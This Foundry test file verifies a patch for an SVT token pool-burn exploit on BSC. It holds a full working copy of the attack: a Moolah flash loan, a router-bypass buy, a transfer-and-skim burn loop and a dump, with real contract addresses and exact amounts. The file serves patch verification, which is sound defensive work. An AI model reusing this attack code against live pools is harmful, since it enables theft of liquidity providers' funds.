// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

import {Test} from "forge-std/Test.sol";
import {console} from "forge-std/console.sol";
import {IERC20} from "forge-std/interfaces/IERC20.sol";

// Patch verification for the SVT (Nov 2026) pool-burn exploit.
//
// The fix (patch/fix.diff): the sell branch of SVTv2._takeFeeAndBurn no longer calls
// _burnFromPool, so a taxed sell costs the seller the 3% fee and nothing else. The pair's SVT
// balance is never burned and sync()ed from the token any more.
//
// The patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/svtv2.sol)
// compiled with the on-chain contract's exact compiler settings, immutables carried over. It is
// built by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// The attack below is the one in test/SVT_exp.sol (same flash amount, same buy budget, same 1 SVT
// seed for the dust LP ticket, same burn loop and dump).
//
// Run: _shared/run_poc.sh 2026-11-SVT_exp -vv

interface ISVT is IERC20 {
    function totalSellBurned() external view returns (uint256);
    function pendingPoolBurn() external view returns (uint256);
    function minPoolReserve() external view returns (uint256);
}

interface IPair is IERC20 {
    function getReserves() external view returns (uint112 r0, uint112 r1, uint32 ts);
    function mint(address to) external returns (uint256 liquidity);
    function skim(address to) external;
}

interface IPancakeRouter {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
    function removeLiquidityETHSupportingFeeOnTransferTokens(
        address token,
        uint256 liquidity,
        uint256 amountTokenMin,
        uint256 amountETHMin,
        address to,
        uint256 deadline
    ) external returns (uint256 amountETH);
}

interface IMoolah {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

contract SVTPatchTest is Test {
    IERC20 constant WBNB = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
    ISVT constant SVT = ISVT(0x8346dE321D8a9984d047DBef7110a133F631A074);
    IPair constant PAIR = IPair(0x696827A935346A7448f2d6fEf502F2e48be54962);
    IPancakeRouter constant ROUTER = IPancakeRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
    IMoolah constant MOOLAH = IMoolah(0x8F73b65B4caAf64FBA2aF91cC5D4a2A1318E5D8C);

    string constant PATCHED_RUNTIME = "patch/runtime/0x8346de321d8a9984d047dbef7110a133f631a074.hex";

    // Same constants as test/SVT_exp.sol (measured from the exploit tx).
    uint256 constant FLASH_AMOUNT = 112_499_271_613_291_967_374;
    uint256 constant BUY_BUDGET = 112_376_894_718_573_399_428;
    uint256 constant SEED = 1e18;
    uint256 constant SWEEP_LP = 600;

    uint256 lpTicket;
    uint256 rounds;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 135_822_760);
        vm.label(address(WBNB), "WBNB");
        vm.label(address(SVT), "SVT");
        vm.label(address(PAIR), "SVT/WBNB");
        vm.label(address(ROUTER), "PancakeRouter");
        vm.label(address(MOOLAH), "Moolah");
    }

    function _applyPatch() internal {
        vm.etch(address(SVT), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    // ---------------------------------------------------------------- tests

    /// Control: on the original code the attack keeps ~102.4 WBNB and empties the pool.
    function test_vulnerable_burnLoopDrainsPool() public {
        MOOLAH.flashLoan(address(WBNB), FLASH_AMOUNT, "");
        uint256 profit = WBNB.balanceOf(address(this));
        (, uint112 wbnbLeft,) = PAIR.getReserves();
        emit log_named_uint("vulnerable: burn-loop rounds", rounds);
        emit log_named_decimal_uint("vulnerable: WBNB kept", profit, 18);
        emit log_named_decimal_uint("vulnerable: pool WBNB left", wbnbLeft, 18);
        assertGt(profit, 100e18, "vulnerable SVT should be drained");
        assertLt(uint256(wbnbLeft), 1e18, "pool WBNB should be drained");
    }

    /// Same attack, patched SVT: the sells no longer shrink the pair's SVT reserve, the dump
    /// cannot buy back the borrowed WBNB, and Moolah's repayment pull reverts the whole tx.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (uint112 svtBefore, uint112 wbnbBefore,) = PAIR.getReserves();
        uint256 burnedBefore = SVT.totalSellBurned();

        vm.expectRevert(bytes("transferFrom reverted"));
        MOOLAH.flashLoan(address(WBNB), FLASH_AMOUNT, "");

        (uint112 svtAfter, uint112 wbnbAfter,) = PAIR.getReserves();
        emit log_named_decimal_uint("patched: pool WBNB reserve after", wbnbAfter, 18);
        emit log_named_decimal_uint("patched: pool SVT reserve after", svtAfter, 18);
        assertEq(WBNB.balanceOf(address(this)), 0, "attacker keeps no WBNB");
        assertEq(wbnbAfter, wbnbBefore, "pool WBNB untouched");
        assertEq(svtAfter, svtBefore, "pool SVT untouched");
        assertEq(SVT.totalSellBurned(), burnedBefore, "nothing burned");
    }

    /// The same steps with the attacker's own WBNB (no flash loan to revert): on the patched
    /// token the burn loop leaves the pair's SVT reserve where it was, and the round trip loses.
    function test_patched_burnLoopNoLongerMovesReserve() public {
        _applyPatch();
        deal(address(WBNB), address(this), FLASH_AMOUNT);
        uint256 spent = WBNB.balanceOf(address(this));
        deal(address(SVT), address(this), SEED);

        _buyStockViaRouterBypass();
        (uint112 svtBeforeLoop, uint112 wbnbBeforeLoop,) = PAIR.getReserves();
        _burnLoop();
        (uint112 svtAfterLoop, uint112 wbnbAfterLoop,) = PAIR.getReserves();
        _dumpStock();
        uint256 got = WBNB.balanceOf(address(this));

        emit log_named_uint("patched: burn-loop rounds", rounds);
        emit log_named_decimal_uint("patched: pool SVT reserve before loop", svtBeforeLoop, 18);
        emit log_named_decimal_uint("patched: pool SVT reserve after loop", svtAfterLoop, 18);
        emit log_named_decimal_uint("patched: WBNB in", spent, 18);
        emit log_named_decimal_uint("patched: WBNB out", got, 18);
        // The only reserve change in the loop is the 600-wei LP burn of the closing router sweep
        // (a few thousand wei of each token); the sells themselves no longer move the SVT reserve.
        assertApproxEqAbs(svtAfterLoop, svtBeforeLoop, 1e9, "sells must not lower the SVT reserve");
        assertApproxEqAbs(wbnbAfterLoop, wbnbBeforeLoop, 1e9, "WBNB reserve unchanged by the loop");
        assertLt(got, spent, "round trip must lose money");
    }

    /// An honest sell through the router still works on the patched token: the seller pays the 3%
    /// fee to the token contract, the pair receives the other 97% and pays out WBNB, and nothing
    /// is burned from the pair.
    function test_patched_honestSellPaysFeeOnly() public {
        _applyPatch();
        address alice = makeAddr("alice");
        uint256 amount = 100e18;
        deal(address(SVT), alice, amount);

        uint256 pairSvtBefore = SVT.balanceOf(address(PAIR));
        uint256 feeBefore = SVT.balanceOf(address(SVT));
        uint256 burnedBefore = SVT.totalSellBurned();
        uint256 pendingBefore = SVT.pendingPoolBurn();

        vm.startPrank(alice);
        SVT.approve(address(ROUTER), amount);
        address[] memory path = new address[](2);
        path[0] = address(SVT);
        path[1] = address(WBNB);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, alice, block.timestamp);
        vm.stopPrank();

        (uint112 svtReserve,,) = PAIR.getReserves();
        emit log_named_decimal_uint("patched: alice WBNB for 100 SVT", WBNB.balanceOf(alice), 18);
        assertEq(SVT.balanceOf(alice), 0, "alice sold everything");
        assertGt(WBNB.balanceOf(alice), 0, "alice received WBNB");
        assertEq(SVT.balanceOf(address(SVT)) - feeBefore, amount * 3 / 100, "3% fee collected");
        assertEq(SVT.balanceOf(address(PAIR)) - pairSvtBefore, amount * 97 / 100, "pair got the other 97%");
        assertEq(uint256(svtReserve), SVT.balanceOf(address(PAIR)), "reserve tracks the swap");
        assertEq(SVT.totalSellBurned(), burnedBefore, "no SVT burned from the pair");
        assertEq(SVT.pendingPoolBurn(), pendingBefore, "no burn queued");
    }

    // ---------------------------------------------------------------- attack (from SVT_exp.sol)

    function onMoolahFlashLoan(uint256 assets, bytes calldata) external {
        require(msg.sender == address(MOOLAH), "bad caller");
        deal(address(SVT), address(this), SEED);
        _buyStockViaRouterBypass();
        _burnLoop();
        _dumpStock();
        WBNB.approve(address(MOOLAH), assets);
    }

    function _buyStockViaRouterBypass() internal {
        SVT.transfer(address(PAIR), SEED);
        WBNB.transfer(address(PAIR), 5000);
        lpTicket = PAIR.mint(address(this));
        PAIR.approve(address(ROUTER), lpTicket);

        WBNB.approve(address(ROUTER), BUY_BUDGET);
        address[] memory buyPath = new address[](2);
        buyPath[0] = address(WBNB);
        buyPath[1] = address(SVT);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            BUY_BUDGET, 0, buyPath, address(ROUTER), block.timestamp
        );
        _sweepRouter();
        console.log("stock acquired    (wei):", SVT.balanceOf(address(this)));
    }

    function _sweepRouter() internal {
        ROUTER.removeLiquidityETHSupportingFeeOnTransferTokens(
            address(SVT), SWEEP_LP, 0, 0, address(this), block.timestamp
        );
    }

    function _burnLoop() internal {
        uint256 floor = SVT.minPoolReserve();
        for (uint256 i = 0; i < 400; i++) {
            uint256 pairBal = SVT.balanceOf(address(PAIR));
            if (pairBal <= floor + 30e18) break;
            uint256 amount = (pairBal * 31) / 1000;
            uint256 bal = SVT.balanceOf(address(this));
            if (amount > bal) amount = bal;
            if (amount == 0) break;
            SVT.transfer(address(PAIR), amount);
            PAIR.skim(address(ROUTER));
            rounds++;
        }
        _sweepRouter();
        (uint112 r0,,) = PAIR.getReserves();
        console.log("burn-loop rounds       :", rounds);
        console.log("pool SVT reserve (post):", uint256(r0));
    }

    function _dumpStock() internal {
        uint256 stock = SVT.balanceOf(address(this));
        SVT.approve(address(ROUTER), stock);
        address[] memory sellPath = new address[](2);
        sellPath[0] = address(SVT);
        sellPath[1] = address(WBNB);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            stock, 0, sellPath, address(this), block.timestamp
        );
    }

    receive() external payable {}
}
